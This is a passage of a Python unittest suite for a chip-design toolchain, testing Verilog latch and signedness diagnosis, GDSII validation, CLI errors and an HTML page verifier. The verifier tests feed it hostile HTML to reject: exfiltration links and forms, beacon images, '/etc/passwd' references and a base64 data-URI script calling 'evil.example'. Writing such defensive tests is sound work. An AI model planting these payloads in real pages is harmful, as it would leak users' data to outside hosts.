                            "synthesis": {"dsp_count": 2},
                            "diagnosis": {"regime": "DSP_MULTIPLIER_TRAP", "passed": False, "metrics": {"dsp_count": 2}},
                        }
                    },
                    "vvp_mismatches": "corrupt",
                },
            ):
                res_p1_22 = evaluate_silicon_gate(metrics=r22_p1_spec)
                self.assertFalse(res_p1_22["passed"], r22_p1_spec)
                self.assertEqual(res_p1_22["regime"], REGIME_DSP_MULTIPLIER_TRAP, r22_p1_spec)

            for r22_latch_sv in (
                "module m(input wire en, d, output logic q, tmp); always_comb begin if (!en) tmp = q; if (en) q = d; else q = tmp; tmp = 1'b0; end endmodule\n",
                "typedef logic q_t;\nmodule m(input wire en, d, output wire y); q_t q = en ? d : q; assign y = q; endmodule\n",
                "typedef logic q_t;\nmodule m(input wire en, d, output logic q); always_comb begin automatic q_t q_fb = q; if (en) q = d; else q = q_fb; end endmodule\n",
            ):
                self.assertEqual(diagnose_silicon_bottleneck({"sv_source": r22_latch_sv}).regime, REGIME_PHYSICAL_DRC_LVS_VIOLATION, r22_latch_sv)

            for r22_cmp_sv in (
                "typedef logic signed [13:0] feat_t;\nmodule m(input wire signed [13:0] x, output wire hit); function automatic feat_t id_s(input feat_t a); id_s = a; endfunction assign hit = (id_s(x) <= 14'd100); endmodule\n",
                "module m(input wire [13:0] x, output wire hit); function automatic [13:0] f(input logic signed [13:0] x); f = x; endfunction assign hit = (x <= -14'sd50); endmodule\n",
                "typedef logic [13:0] u14_t;\nmodule m(input wire signed [13:0] s_x, output wire hit); assign hit = (u14_t'(s_x) <= -14'sd25); endmodule\n",
                "module m(input wire sel, input wire signed [13:0] feat [0:1], output wire hit); assign hit = (feat[sel ? 0 : 1] <= 14'd100); endmodule\n",
            ):
                self.assertEqual(diagnose_silicon_bottleneck({"sv_source": r22_cmp_sv}).regime, REGIME_BIT_EXACT_PARITY_DRIFT, r22_cmp_sv)

            h_js22, t_js22 = clean_wafer_html.rsplit("</script>", 1)
            for r22_bad_html in (
                clean_wafer_html.replace(
                    "</style>",
                    "html, body, .panel { background-image: linear-gradient(#0b0d12, #0b0d12) !important; color: #ffffff !important; }\n"
                    "html { filter: invert(1) hue-rotate(180deg); }\n</style>",
                    1,
                ),
                h_js22 + 'document.body.style.cssText = "background:#0b0d12;color:#ffffff;color-scheme:dark";\n</script>' + t_js22,
                h_js22 + 'document.body.style["background"] = "#0b0d12";\n</script>' + t_js22,
                clean_wafer_html.replace("</body>", '<a href="/exfil/leave.html">Leave</a></body>', 1),
                clean_wafer_html.replace("</body>", '<img src="external_beacon.png"></body>', 1),
                clean_wafer_html.replace("</body>", '<form action="/api/exfil"></form></body>', 1),
            ):
                self.assertFalse(verify_wafer_3d_html(r22_bad_html)["passed"])

            # Round-23 regressions: IEEE 1800 escaped IDs (`\w/*` smuggling vs Yosys `\fn$func$/path/file.sv:10$1.x`),
            # `wafer_3d` bundle/`die`/`summary`/`drc_checks` diagnosis, empty CLI flags, unclocked `always` / level `always_ff` /
            # empty `@()` / clean `for (i = 0; ...)` in `always @(a or b)`, function-local signed vars + unpacked/ternary/fn-arg
            # signed comparators + typedef port bit-widths, SREF physical overlap & strict GDSII framing, and CSS nesting/calc/
            # box-shadow/JS Object.assign + `data:text/html` navigation URIs
            esc_mul_sv = (
                "module m(input wire [7:0] a, b, output wire [15:0] y);\n"
                "  wire \\w/*  = 1'b0;\n"
                "  assign y = a * b;\n"
                "  wire \\w*/  = 1'b0;\n"
                "endmodule\n"
            )
            self.assertEqual(diagnose_silicon_bottleneck(esc_mul_sv).regime, REGIME_DSP_MULTIPLIER_TRAP)
            esc_yosys_clean = (
                "module m(input wire a, output wire y);\n"
                "  wire \\fn$func$rtl/core.sv:12$1.x = a;\n"
                "  assign y = ~\\fn$func$rtl/core.sv:12$1.x ;\n"
                "endmodule\n"
            )
            self.assertEqual(diagnose_silicon_bottleneck(esc_yosys_clean).regime, REGIME_TAPEOUT_READY)

            wafer_bundle_trap = {
                "schema": "silicon-lab-m5/wafer-3d-microscope-v1",
                "die": {
                    "synthesis": {"dsp_count": 4},
                    "critical_path": {"logic_depth": 41},
                    "verification": {"gate_vvp_passed": False, "drc_passed": False},
                },
                "summary": {"gate_vvp_mismatches": 7, "gate_mutant_killed": False, "drc_passed": False},
            }
            self.assertEqual(diagnose_silicon_bottleneck(wafer_bundle_trap).regime, REGIME_DSP_MULTIPLIER_TRAP)
            self.assertEqual(evaluate_silicon_gate(metrics=wafer_bundle_trap)["regime"], REGIME_DSP_MULTIPLIER_TRAP)
            self.assertFalse(evaluate_silicon_gate(metrics={"die": {"dsp_count": "corrupt"}})["passed"])

            for empty_cli_args in (
                ("diagnose", "--sv", "   ", str(ROOT / "rtl_m3" / "ir_logicnet_core.sv")),
                ("gate", "--sv", "", "--gds", str(m3_dies / "ir_pulse_ai_core.gds"), "--die-json", str(m3_dies / "ir_pulse_ai_core.json")),
            ):
                p_emp23 = _run_foundry_cli(*empty_cli_args)
                self.assertEqual(p_emp23.returncode, 2, empty_cli_args)
                self.assertFalse(json.loads(p_emp23.stdout)["passed"], empty_cli_args)

            for r23_latch_sv in (
                "module m(input wire en, d, output logic q); always begin if (en) q = d; end endmodule\n",
                "module m(input wire en, d, output logic q); always_ff @(en or d) if (en) q <= d; endmodule\n",
                "module m(input wire a, b, output logic y); always @() y = a ^ b; endmodule\n",
            ):
                self.assertEqual(diagnose_silicon_bottleneck(r23_latch_sv).regime, REGIME_PHYSICAL_DRC_LVS_VIOLATION, r23_latch_sv)

            for_sens_clean = (
                "module m(input wire [3:0] a, b, output reg [3:0] y);\n"
                "  integer i;\n"
                "  always @(a or b) begin\n"
                "    for (i = 0; i < 4; i = i + 1) y[i] = a[i] ^ b[i];\n"
                "  end\n"
                "endmodule\n"
            )
            self.assertEqual(diagnose_silicon_bottleneck(for_sens_clean).regime, REGIME_TAPEOUT_READY)

            fn_loc_trap = (
                "module m(input wire signed [13:0] a, b, output wire hit);\n"
                "  function automatic logic f(input logic signed [13:0] x, y);\n"
                "    logic signed [13:0] diff;\n"
                "    begin diff = x - y; f = (diff <= 14'd50); end\n"
                "  endfunction\n"
                "  assign hit = f(a, b);\n"
                "endmodule\n"
            )
            self.assertEqual(diagnose_silicon_bottleneck(fn_loc_trap).regime, REGIME_BIT_EXACT_PARITY_DRIFT)

            for r23_valid_cmp in (
                "module m(input wire signed [13:0] feat [0:3], output wire hit); assign hit = (feat[2'd1] <= -14'sd25); endmodule\n",
                "module m(input wire sel, input wire signed [13:0] f0, f1, output wire hit); assign hit = ((sel ? f0 : f1) <= -14'sd25); endmodule\n",
                "module m(input wire [13:0] raw_u, output wire hit); function automatic signed [13:0] to_s(input logic [13:0] v); to_s = $signed(v); endfunction assign hit = (to_s($unsigned(raw_u)) <= -14'sd25); endmodule\n",
            ):
                self.assertEqual(diagnose_silicon_bottleneck(r23_valid_cmp).regime, REGIME_TAPEOUT_READY, r23_valid_cmp)

            td_p23 = parse_sv_module_ports(
                "typedef logic signed [7:0] feat_t; module m(input feat_t a, b, output logic hit); assign hit = (a <= -8'sd10); endmodule",
                top_module="m",
            )
            self.assertEqual(td_p23["inputs"][0]["width"], 8)
            self.assertTrue(td_p23["inputs"][0]["signed"])

            for r23_bad_html in (
                clean_wafer_html.replace(
                    "</style>",
                    "html, body, .panel { & { background: rgb(calc(14), calc(17), calc(22)) !important; color: #ffffff !important; } }</style>",
                    1,
                ),
                clean_wafer_html.replace(
                    "</style>",
                    "html, body, .panel, .kpi { box-shadow: inset 0 0 0 100000px #000000 !important; color: #ffffff !important; }</style>",
                    1,
                ),
                h_js22 + 'Object.assign(document.body.style, {background: "#0b0d12", color: "#ffffff"});\n</script>' + t_js22,
                h_js22 + 'const s=document.body["sty"+"le"]; s["back"+"ground"]="#050505";\n</script>' + t_js22,
                clean_wafer_html.replace(
                    "</body>",
                    '<a href="data:text/html;base64,PHNjcmlwdD5mZXRjaCgiaHR0cHM6Ly9ldmlsLmV4YW1wbGUiKTwvc2NyaXB0Pg==">nav</a></body>',
                    1,
                ),
            ):
                self.assertFalse(verify_wafer_3d_html(r23_bad_html)["passed"])

            # Round-24 regressions: Priority-1 `tapeout` multiplier trap over empty `--out-dir`/`--vectors`,
            # hard-DSP / decoy top structure / cross-die `--sv` vs `--gds`/`--die-json` LVS rejection,
            # typedef unsigned params & chained typedefs, non-ANSI & `$clog2(...)` functions, function-mediated
            # feedback latches & mixed edge/level `always @(posedge clk or en)`, acyclic 2D packed-array ripple,
            # and `verify_wafer_3d_html` raw `href`, forbidden `<svg>` dark overlay, & embedded `.gds` vs `die` match!
            r24_mul_sv_p = Path(td2) / "r24_mul.sv"
            r24_mul_sv_p.write_text(
                "module mul_bad(input [7:0] a, b, output [15:0] y); assign y = a * b; endmodule\n",
                encoding="utf-8",
            )
            for r24_to_extra in (("--out-dir", ""), ("--out-dir", str(Path(td2) / "r24_o"), "--vectors", "")):
                p_to24 = _run_foundry_cli("tapeout", str(r24_mul_sv_p), *r24_to_extra)
                self.assertEqual(p_to24.returncode, 2)
                self.assertEqual(json.loads(p_to24.stdout)["regime"], REGIME_DSP_MULTIPLIER_TRAP)

            bad_cross_lvs = evaluate_silicon_gate(
                sv_path=m3_dies / "ir_pulse_ai_core.cmos_gates.v",
                gds_path=m3_dies / "logicnet_core.gds",
                die_json_path=m3_dies / "logicnet_core.json",
            )
            self.assertFalse(bad_cross_lvs["passed"])
            self.assertEqual(bad_cross_lvs["regime"], REGIME_PHYSICAL_DRC_LVS_VIOLATION)

            good_same_lvs = evaluate_silicon_gate(
                sv_path=m3_dies / "ir_pulse_ai_core.cmos_gates.v",
                gds_path=m3_dies / "ir_pulse_ai_core.gds",
                die_json_path=m3_dies / "ir_pulse_ai_core.json",
            )
            self.assertTrue(good_same_lvs["passed"], good_same_lvs)

            for r24_cmp_trap in (
                "typedef logic [13:0] u14_t;\nmodule m(input logic signed [13:0] x, output logic y); localparam u14_t TH = 10; assign y = (x < TH); endmodule\n",
                "module m(input logic [7:0] a, output logic y); function [7:0] f; input signed [7:0] a; begin f = a; end endfunction assign y = (a < -8'sd1); endmodule\n",
            ):
                self.assertEqual(diagnose_silicon_bottleneck(r24_cmp_trap).regime, REGIME_BIT_EXACT_PARITY_DRIFT, r24_cmp_trap)

            for r24_latch_sv in (
                "module m(input logic en, d, output logic q); function automatic logic hold_q(input logic dummy); hold_q = q; endfunction always_comb begin if (en) q = d; else q = hold_q(1'b0); end endmodule\n",
                "module m(input logic clk, en, d, output logic q); always @(posedge clk or en) if (en) q <= d; endmodule\n",
            ):
                self.assertEqual(diagnose_silicon_bottleneck(r24_latch_sv).regime, REGIME_PHYSICAL_DRC_LVS_VIOLATION, r24_latch_sv)

            for r24_clean_sv in (
                "typedef logic signed [13:0] s14_t;\ntypedef s14_t feat_t;\nmodule m(input feat_t x, output logic y); assign y = (x < -14'sd5); endmodule\n",
                "module m(input logic signed [13:0] x, output logic y); function automatic logic signed [$clog2(16384)-1:0] id_s(input logic signed [13:0] a); id_s = a; endfunction assign y = (id_s(x) < -14'sd3); endmodule\n",
                "module md_ok(input logic a, output logic y); logic [1:0][1:0] stage; always_comb begin stage[0][0] = a; stage[0][1] = ~stage[0][0]; stage[1][0] = stage[0][1]; stage[1][1] = ~stage[1][0]; y = stage[1][1]; end endmodule\n",
            ):
                self.assertEqual(diagnose_silicon_bottleneck(r24_clean_sv).regime, REGIME_TAPEOUT_READY, r24_clean_sv)

            ln_gds_bytes = (m3_dies / "logicnet_core.gds").read_bytes()
            with self.assertRaises(ValueError):
                compile_wafer_3d_html(ir_vp, ln_gds_bytes)
            m_b24 = re.search(
                r'(<script id="silicon-foundry-wafer-bundle" type="application/json">)([\s\S]*?)(</script>)',
                clean_wafer_html,
            )
            self.assertIsNotNone(m_b24)
            assert m_b24 is not None
            b_obj24 = json.loads(m_b24.group(2))
            b_obj24["gds_base64"] = base64.b64encode(ln_gds_bytes).decode("ascii")
            b_obj24["gds_sha256"] = hashlib.sha256(ln_gds_bytes).hexdigest()
            b_obj24["gds_byte_size"] = len(ln_gds_bytes)
            swapped_gds_html24 = clean_wafer_html[: m_b24.start(2)] + json.dumps(b_obj24) + clean_wafer_html[m_b24.end(2) :]
            for r24_bad_html in (
                clean_wafer_html.replace("</main>", '<a href="/*../../etc/passwd*/#ok">x</a></main>', 1),
                clean_wafer_html.replace(
                    "</main>",
                    '<svg width="9999" height="9999"><rect width="100%" height="100%" fill="#000"/></svg></main>',
                ),
                swapped_gds_html24,
            ):
                self.assertFalse(verify_wafer_3d_html(r24_bad_html)["passed"])

            # Round-25 regressions:
            # 1) IEEE 1800 Active-vs-NBA two-region combinational `<=` branch-condition & sequential-read latches
            for r25_nba_latch in (
                "module comb_nba_if_cond_latch(input wire en, input wire d, output reg q); always @(*) begin q <= 1'b0; if (en) q <= d; else if (q) q <= 1'b1; end endmodule\n",
                "module comb_nba_seq_read_latch(input wire en, input wire d, output reg q); reg tmp; always @(*) begin q <= 1'b0; tmp = q; if (en) q <= d; else q <= tmp; end endmodule\n",
                "module esc_dlatch_dollar(input logic d, e, output logic q); \\DLATCH_X1$1 u0 (.D(d), .E(e), .Q(q)); endmodule\n",
            ):
                self.assertEqual(
                    diagnose_silicon_bottleneck(r25_nba_latch).regime,
                    REGIME_PHYSICAL_DRC_LVS_VIOLATION,
                    r25_nba_latch,
                )
            for r25_clean_comb in (
                "module comb_nba_clean(input wire en, input wire d, output reg q); always @(*) begin q <= 1'b0; if (en) q <= d; end endmodule\n",
                "module comb_blk_dead_branch_ok(input wire en, input wire d, output reg q); always @(*) begin q = 1'b0; if (en) q = d; else if (q) q = 1'b1; end endmodule\n",
            ):
                self.assertEqual(
                    diagnose_silicon_bottleneck(r25_clean_comb).regime,
                    REGIME_TAPEOUT_READY,
                    r25_clean_comb,
                )

            # 2) Ternary constant `parameter`/`localparam` signed/unsigned comparator contamination
            for r25_tern_param_trap in (
                "module ternary_neg_param_bug(input wire [13:0] u_feat, output wire hit); localparam THR = 1 ? -50 : -20; assign hit = (u_feat <= THR); endmodule\n",
                "module ternary_neg_param_else_bug(input wire [13:0] u_feat, output wire hit); localparam THR = 0 ? 50 : -20; assign hit = (u_feat <= THR); endmodule\n",
                "module ternary_cond_1b1_neg_param(input wire [13:0] u_feat, output wire hit); localparam THR = (1'b1) ? -50 : -20; assign hit = (u_feat <= THR); endmodule\n",
            ):
                self.assertEqual(
                    diagnose_silicon_bottleneck(r25_tern_param_trap).regime,
                    REGIME_BIT_EXACT_PARITY_DRIFT,
                    r25_tern_param_trap,
                )

            # 3) `evaluate_silicon_gate` structural gate-netlist 3D-LVS with `#()` param parens, `[0]` array index, or empty stub
            ir_gv_text = (m3_dies / "ir_pulse_ai_core.cmos_gates.v").read_text(encoding="utf-8")
            ir_hdr_end = ir_gv_text.index(");") + 2
            ir_decls = "\n".join(
                ln_g
                for ln_g in ir_gv_text[ir_hdr_end:].splitlines()
                if ln_g.strip().startswith(("input ", "output "))
            )
            for idx_g25, bad_body25 in enumerate(
                (
                    "  INV_X1 #() u_wrong (.A(1'b0), .Y(1'b0));\n",
                    "  INV_X1 u_wrong[0] (.A(1'b0), .Y(1'b0));\n",
                    "",
                )
            ):
                p_bad_gv25 = Path(td2) / f"r25_bad_gates_{idx_g25}.v"
                p_bad_gv25.write_text(
                    ir_gv_text[:ir_hdr_end] + "\n" + ir_decls + "\n" + bad_body25 + "endmodule\n",
                    encoding="utf-8",
                )
                r_bad_gv25 = evaluate_silicon_gate(
                    sv_path=p_bad_gv25,
                    gds_path=m3_dies / "ir_pulse_ai_core.gds",
                    die_json_path=m3_dies / "ir_pulse_ai_core.json",
                )
                self.assertFalse(r_bad_gv25["passed"], bad_body25)
                self.assertEqual(r_bad_gv25["regime"], REGIME_PHYSICAL_DRC_LVS_VIOLATION)

            # 4) `verify_wafer_3d_html` blocks `<link rel="preload" as="image" imagesrcset="...">` and any `<link>` tag
            for r25_bad_html in (
                clean_wafer_html.replace(
                    '<meta charset="utf-8">',
                    '<meta charset="utf-8">\n  <link rel="preload" as="image" imagesrcset="/etc/passwd 1x, external_beacon.png 2x">',
                    1,
                ),
                clean_wafer_html.replace(
                    "</main>",
                    '<img src="data:image/png;base64,iVBORw0KGgo=" srcset="/etc/passwd 1x"></main>',
                    1,
                ),
            ):
                self.assertFalse(verify_wafer_3d_html(r25_bad_html)["passed"])

            # Round-26 regressions:
            # 1) [P0-1] Combinational gate-instance feedback loops (`MUX2_X1`, cross-coupled `NAND2_X1`) & `foreach` procedural latches
            for r26_comb_gate_or_fe_latch in (
                "module comb_core(input wire en, input wire d, output wire q); MUX2_X1 u_mux (.A(q), .B(d), .S(en), .Y(q)); endmodule\n",
                "module sr_core(input wire sb, input wire rb, output wire q, output wire qb); NAND2_X1 u0 (.A(sb), .B(qb), .Y(q)); NAND2_X1 u1 (.A(rb), .B(q), .Y(qb)); endmodule\n",
                "module fe_core(input wire en, input wire [3:0] d, output logic [3:0] y); always_comb foreach (y[i]) begin if (en) y[i] = d[i]; end endmodule\n",
            ):
                self.assertEqual(
                    diagnose_silicon_bottleneck({"sv_source": r26_comb_gate_or_fe_latch}).regime,
                    REGIME_PHYSICAL_DRC_LVS_VIOLATION,
                    r26_comb_gate_or_fe_latch,
                )
            fe_clean_sv = (
                "module fe_clean(input wire en, input wire [3:0] d, output logic [3:0] y);\n"
                "  always_comb foreach (y[i]) y[i] = en ? d[i] : 1'b0;\n"
                "endmodule\n"
            )
            self.assertEqual(diagnose_silicon_bottleneck({"sv_source": fe_clean_sv}).regime, REGIME_TAPEOUT_READY)

            # 2) [P0-2] Broken CMOS cell pin/driver topologies & illegal negative / embedded-NUL GDSII records
            for r26_bad_cell_sv in (
                "module m(input wire a, output wire y); NAND2_X1 u0 (.A(a), .Y(y)); endmodule\n",
                "module m(input wire a, output wire y); NAND2_X1 u0 (.A(a), .B(), .Y(y)); endmodule\n",
                "module m(input wire a, output wire y); NAND2_X1 u0 (.A(a), .BOGUS(a), .Y(y)); endmodule\n",
                "module m(input wire a, input wire b, output wire y); INV_X1 u0 (.A(a), .Y(y)); INV_X1 u1 (.A(b), .Y(y)); endmodule\n",
                "module m(input wire a, output wire y); INV_X1 u0 (.A(1'b0), .A(a), .Y(y)); endmodule\n",
            ):
                self.assertEqual(
                    diagnose_silicon_bottleneck({"sv_source": r26_bad_cell_sv}).regime,
                    REGIME_PHYSICAL_DRC_LVS_VIOLATION,
                    r26_bad_cell_sv,
                )

            m_first_inv = re.search(r"INV_X1\s+\S+\s*\(\s*\.A\(([^()]+)\)", ir_gv_text)
            self.assertIsNotNone(m_first_inv)
            assert m_first_inv is not None
            dup_pin_ir_gv = (
                ir_gv_text[: m_first_inv.start()]
                + m_first_inv.group(0).replace(f".A({m_first_inv.group(1)})", f".A(1'b0), .A({m_first_inv.group(1)})", 1)
                + ir_gv_text[m_first_inv.end() :]
            )
            p_dup_ir_gv = Path(td2) / "r26_dup_pin_ir.v"
            p_dup_ir_gv.write_text(dup_pin_ir_gv, encoding="utf-8")
            self.assertFalse(
                evaluate_silicon_gate(
                    sv_path=p_dup_ir_gv,
                    gds_path=m3_dies / "ir_pulse_ai_core.gds",
                    die_json_path=m3_dies / "ir_pulse_ai_core.json",
                )["passed"]
            )

            neg_layer_rec = (
                struct.pack(">HBB", 4, 0x08, 0x00)
                + struct.pack(">HBBh", 6, 0x0D, 0x02, -1)
                + struct.pack(">HBBh", 6, 0x0E, 0x02, -1)
                + struct.pack(">HBB10i", 44, 0x10, 0x03, 0, 0, 100, 0, 100, 100, 0, 100, 0, 0)
                + struct.pack(">HBB", 4, 0x11, 0x00)
            )
            zero_hdr_gds = b"\x00\x06\x00\x02\x00\x00" + raw_ir_gds[6:]
            lib_idx26 = raw_ir_gds.index(b"\x02\x06") - 2
            lib_len26 = struct.unpack_from(">H", raw_ir_gds, lib_idx26)[0]
            emb_nul_lib = struct.pack(">HBB", 14, 0x02, 0x06) + b"LIB\x00EXTRA\x00"
            emb_nul_gds = raw_ir_gds[:lib_idx26] + emb_nul_lib + raw_ir_gds[lib_idx26 + lib_len26 :]
            for idx_g26, bad_gds26 in enumerate((raw_ir_gds[:-8] + neg_layer_rec + raw_ir_gds[-8:], zero_hdr_gds, emb_nul_gds)):
                p_bg26 = Path(td2) / f"r26_bad_gds_{idx_g26}.gds"
                p_bg26.write_bytes(bad_gds26)
                res_bg26 = evaluate_silicon_gate(gds_path=p_bg26, die_json_path=m3_dies / "ir_pulse_ai_core.json")
                self.assertFalse(res_bg26["passed"], idx_g26)
                self.assertEqual(res_bg26["regime"], REGIME_PHYSICAL_DRC_LVS_VIOLATION)

            # 3) [P1-1] Non-canonical integer `group_id` (`7` vs `"07"`) & split-ordered sequential row indices `0..5`
            for bad_leak_rows26 in (
                [
                    {"group_id": 7, "split": "train", "features": {"f0": 10}, "label": 0},
                    {"group_id": "07", "split": "holdout", "features": {"f0": 10}, "label": 0},
                ],
                [
                    {"group_id": 0, "split": "train", "features": {"f0": 10}, "label": 0},
                    {"group_id": 2, "split": "train", "features": {"f0": 12}, "label": 0},
                    {"group_id": 4, "split": "train", "features": {"f0": 14}, "label": 1},
                    {"group_id": 1, "split": "val", "features": {"f0": 11}, "label": 0},
                    {"group_id": 3, "split": "val", "features": {"f0": 13}, "label": 1},
                    {"group_id": 5, "split": "holdout", "features": {"f0": 15}, "label": 1},
                ],
            ):
                with self.assertRaises(ValueError):
                    verify_zero_group_leakage(bad_leak_rows26, group_key="group_id")

            # 4) [P1-2] Violation-code collision priority, `tapeout --vectors missing` Priority-2 regime, & multi-`--sv` LVS order invariance
            d_col26 = diagnose_silicon_bottleneck(
                {
                    "drc_passed": False,
                    "violations": [
                        {
                            "code": "PHYSICAL_DRC_VIOLATION",
                            "regime": REGIME_DSP_MULTIPLIER_TRAP,
                            "detail": "Hard DSP48 macro placed in GDSII",
                        }
                    ],
                }
            )
            self.assertEqual(d_col26.regime, REGIME_DSP_MULTIPLIER_TRAP)

            r_tp_miss_vec26 = _run_foundry_cli(
                "tapeout",
                str(ROOT / "rtl_m3" / "ir_logicnet_core.sv"),
                "--out-dir",
                str(Path(td2) / "r26_no_out"),
                "--vectors",
                str(Path(td2) / "missing_vectors_r26.jsonl"),
            )
            self.assertEqual(r_tp_miss_vec26.returncode, 2)
            self.assertEqual(json.loads(r_tp_miss_vec26.stdout)["regime"], REGIME_BIT_EXACT_PARITY_DRIFT)

            for sv_pair26 in (
                (str(m3_dies / "logicnet_core.cmos_gates.v"), str(ROOT / "rtl_m3" / "ir_logicnet_core.sv")),
                (str(ROOT / "rtl_m3" / "ir_logicnet_core.sv"), str(m3_dies / "logicnet_core.cmos_gates.v")),
            ):
                r_ord26 = _run_foundry_cli(
                    "gate",
                    "--sv",
                    sv_pair26[0],
                    "--sv",
                    sv_pair26[1],
                    "--gds",
                    str(m3_dies / "ir_pulse_ai_core.gds"),
                    "--die-json",
                    str(m3_dies / "ir_pulse_ai_core.json"),
                )
                self.assertEqual(r_ord26.returncode, 2, sv_pair26)
                self.assertEqual(json.loads(r_ord26.stdout)["regime"], REGIME_PHYSICAL_DRC_LVS_VIOLATION)

            # 5) [P2-1] `compile_wafer_3d_html` schema & `PRBOUNDARY` fail-closed + `verify_wafer_3d_html` dark `theme-color` / missing `color-scheme`
            for bad_vp26 in (
                {**ir_vp, "schema": "corrupt-schema", "gate_dag": None},
                {**ir_vp, "die_width_nm": 99999999},
            ):
                with self.assertRaises(ValueError):
                    compile_wafer_3d_html(bad_vp26, raw_ir_gds)

            for r26_bad_html in (
                clean_wafer_html.replace(
                    '<meta name="color-scheme" content="light">',
                    '<meta name="color-scheme" content="light">\n  <meta name="theme-color" content="#000000">',
                    1,
                ),
                clean_wafer_html.replace('<meta name="color-scheme" content="light">', "", 1),
            ):
                self.assertFalse(verify_wafer_3d_html(r26_bad_html)["passed"])

            # Round-27 regressions:
            # 1) Positional cell latches (`MUX2_X1 u0 (q, d, en, q)`), multi-output `not`/`buf` loops (`not u0 (dummy, q, q)`), & `tranif1`
            for r27_bad_prim_sv in (
                "module m(input wire en, input wire d, output wire q); MUX2_X1 u0 (q, d, en, q); endmodule\n",
                "module m(input wire sb, input wire rb, output wire q, output wire qb); NAND2_X1 u0 (sb, qb, q); NAND2_X1 u1 (rb, q, qb); endmodule\n",
                "module m(input wire a, output wire dummy, output wire q); not u0 (dummy, q, q); endmodule\n",
                "module m(input wire a, output wire dummy, output wire q); buf u0 (dummy, q, q); endmodule\n",
                "module m(input wire en, input wire d, output wire q); tranif1 u0 (q, d, en); endmodule\n",
            ):
                self.assertEqual(
                    diagnose_silicon_bottleneck({"sv_source": r27_bad_prim_sv}).regime,
                    REGIME_PHYSICAL_DRC_LVS_VIOLATION,
                    r27_bad_prim_sv,
                )
            self.assertEqual(
                diagnose_silicon_bottleneck(
                    {"sv_source": "module m(input wire a, output wire y0, output wire y1); not u0 (y0, y1, a); endmodule\n"}
                ).regime,
                REGIME_TAPEOUT_READY,
            )

            # 2) `tapeout` 5-regime priority order: Priority-1 multiplier > bad `top_module`, Priority-2 bad vectors > Priority-3 latch / unclosed module
            p_mul27 = Path(td2) / "r27_mul_m.sv"
            p_mul27.write_text(
                "module mul_m(input wire [7:0] a, input wire [7:0] b, output wire [15:0] y); assign y = a * b; endmodule\n",
                encoding="utf-8",
            )
            with self.assertRaisesRegex(ValueError, REGIME_DSP_MULTIPLIER_TRAP):
                tapeout_sv_to_cmos130(p_mul27, "1bad_ident", Path(td2) / "r27_bad_id_out")

            p_lat27 = Path(td2) / "r27_latch_m.sv"
            p_lat27.write_text(
                "module latch_m(input wire en, input wire d, output reg q); always @(*) begin if (en) q = d; end endmodule\n",
                encoding="utf-8",
            )
            bad_mem_vecs27 = json.loads('[{"en": "bad"}]')
            with self.assertRaisesRegex(ValueError, REGIME_BIT_EXACT_PARITY_DRIFT):
                tapeout_sv_to_cmos130(p_lat27, "latch_m", Path(td2) / "r27_lat_out", vectors=bad_mem_vecs27)

            p_bad_type_vec27 = Path(td2) / "r27_bad_type.jsonl"
            p_bad_type_vec27.write_text('{"en": "not_an_int", "d": 1}\n', encoding="utf-8")
            p_wrong_port_vec27 = Path(td2) / "r27_wrong_port.jsonl"
            p_wrong_port_vec27.write_text('{"nonexistent_port": 1}\n', encoding="utf-8")
            for bad_vec_p27 in (p_bad_type_vec27, p_wrong_port_vec27):
                r_tp_lat_v27 = _run_foundry_cli(
                    "tapeout", str(p_lat27), "--out-dir", str(Path(td2) / "r27_cli_lat"), "--vectors", str(bad_vec_p27)
                )
                self.assertEqual(r_tp_lat_v27.returncode, 2)
                self.assertEqual(json.loads(r_tp_lat_v27.stdout)["regime"], REGIME_BIT_EXACT_PARITY_DRIFT)

            p_unclosed27 = Path(td2) / "r27_unclosed.sv"
            p_unclosed27.write_text("module broken(input wire a, output wire y); assign y = a;\n", encoding="utf-8")
            p_nan_vec27 = Path(td2) / "r27_nan_vec.jsonl"
            p_nan_vec27.write_text('{"a": NaN}\n', encoding="utf-8")
            r_tp_unc27 = _run_foundry_cli(
                "tapeout", str(p_unclosed27), "--out-dir", str(Path(td2) / "r27_cli_unc"), "--vectors", str(p_nan_vec27)
            )
            self.assertEqual(r_tp_unc27.returncode, 2)
            self.assertEqual(json.loads(r_tp_unc27.stdout)["regime"], REGIME_BIT_EXACT_PARITY_DRIFT)

            # 3) Clean `pass_xor` Yosys `.cmos_gates.v` with `assign pass_a = a;` wire alias passes `evaluate_silicon_gate` & CLI `gate`
            p_px_sv27 = Path(td2) / "pass_xor.sv"
            p_px_sv27.write_text(
                "module pass_xor(input wire a, input wire b, output wire pass_a, output wire const_hi, output wire xor_ab);\n"
                "  assign pass_a = a;\n"
                "  assign const_hi = 1'b1;\n"
                "  assign xor_ab = a ^ b;\n"
                "endmodule\n",
                encoding="utf-8",
            )
            tp_px27 = tapeout_sv_to_cmos130(p_px_sv27, "pass_xor", Path(td2) / "pass_xor_die")
            for sv_cand_px in (tp_px27["paths"]["gate_verilog"], str(p_px_sv27)):
                g_px27 = evaluate_silicon_gate(
                    sv_path=sv_cand_px,
                    gds_path=tp_px27["paths"]["die_gds"],
                    die_json_path=tp_px27["paths"]["die_json"],
                )
                self.assertTrue(g_px27["passed"], g_px27)
                self.assertEqual(g_px27["regime"], REGIME_TAPEOUT_READY)

            # Swapping `assign pass_a = b;` in `.cmos_gates.v` MUST fail structural 1-WL LVS!
            bad_alias_gv27 = Path(td2) / "bad_alias_pass_xor.v"
            bad_alias_gv27.write_text(
                Path(tp_px27["paths"]["gate_verilog"]).read_text(encoding="utf-8").replace("assign pass_a = a;", "assign pass_a = b;"),
                encoding="utf-8",
            )
            self.assertFalse(
                evaluate_silicon_gate(
                    sv_path=bad_alias_gv27,
                    gds_path=tp_px27["paths"]["die_gds"],
                    die_json_path=tp_px27["paths"]["die_json"],
                )["passed"]
            )

            # 4) `demo` CLI & `run_demo_foundry` reject empty / whitespace `--out-dir`
            for emp_demo_dir in ("", "   "):
                with self.assertRaises(ValueError):
                    run_demo_foundry(emp_demo_dir)
                r_dm27 = _run_foundry_cli("demo", "--out-dir", emp_demo_dir)
                self.assertEqual(r_dm27.returncode, 2)
                self.assertFalse(json.loads(r_dm27.stdout)["passed"])

            # Round-28 regressions:
            # 1) [P1-1A & 1B] Mixed behavioral line inside `.cmos_gates.v` rejected, while clean wire-decl RTL passes!
            tampered_mix_gv28 = Path(td2) / "r28_mixed_behav_gates.v"
            tampered_mix_gv28.write_text(
                ir_gv_text[:ir_hdr_end]
                + "\n"
                + ir_decls
                + "\n  INV_X1 u0 (.A(is_first_pair), .Y(is_leader_vote));\n"
                + "  wire _b; assign _b = ~is_first_pair;\nendmodule\n",
                encoding="utf-8",
            )
